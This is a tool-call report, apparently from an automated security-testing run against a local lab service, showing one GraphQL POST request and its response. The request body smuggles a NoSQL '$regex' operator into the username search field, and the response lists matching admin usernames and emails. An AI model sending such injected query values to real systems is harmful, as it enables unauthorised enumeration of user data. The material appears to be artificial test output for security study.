# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: regex_control_username
- **Call ID**: 3KvNP9v9HbMnKn5F9yxfWZCVG3x

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"query { users(search: \"{\\\"username\\\": {\\\"$regex\\\": \\\"^a\\\"}}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:5003/api/users
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/api/users)
[info] request packet (391 bytes):
POST /api/users HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 159

{"query":"query { users(search: \"{\\\"username\\\": {\\\"$regex\\\": \\\"^a\\\"}}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}
[info] remote 127.0.0.1:5003 is open
[info] dns: 289ns, connect: 291.428µs, server: 9.379141ms, total: 20.436455ms
[info] response: HTTP/1.1 200 OK (body size: 200)
[info] response packet [size:366] saved to /home/djx/yakit-projects/temp/http-response-3636546458.txt
[info] response packet (366 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:20:55 GMT
Content-Type: application/json
Connection: close
Content-Length: 200

{
  "users": [
    {
      "email": "admin@heytheregotrythis.com",
      "username": "admin"
    },
    {
      "email": "admin2@goodyoutriedsomethingelse.com",
      "username": "admin2"
    }
  ]
}

``````````

## STDERR

(empty)
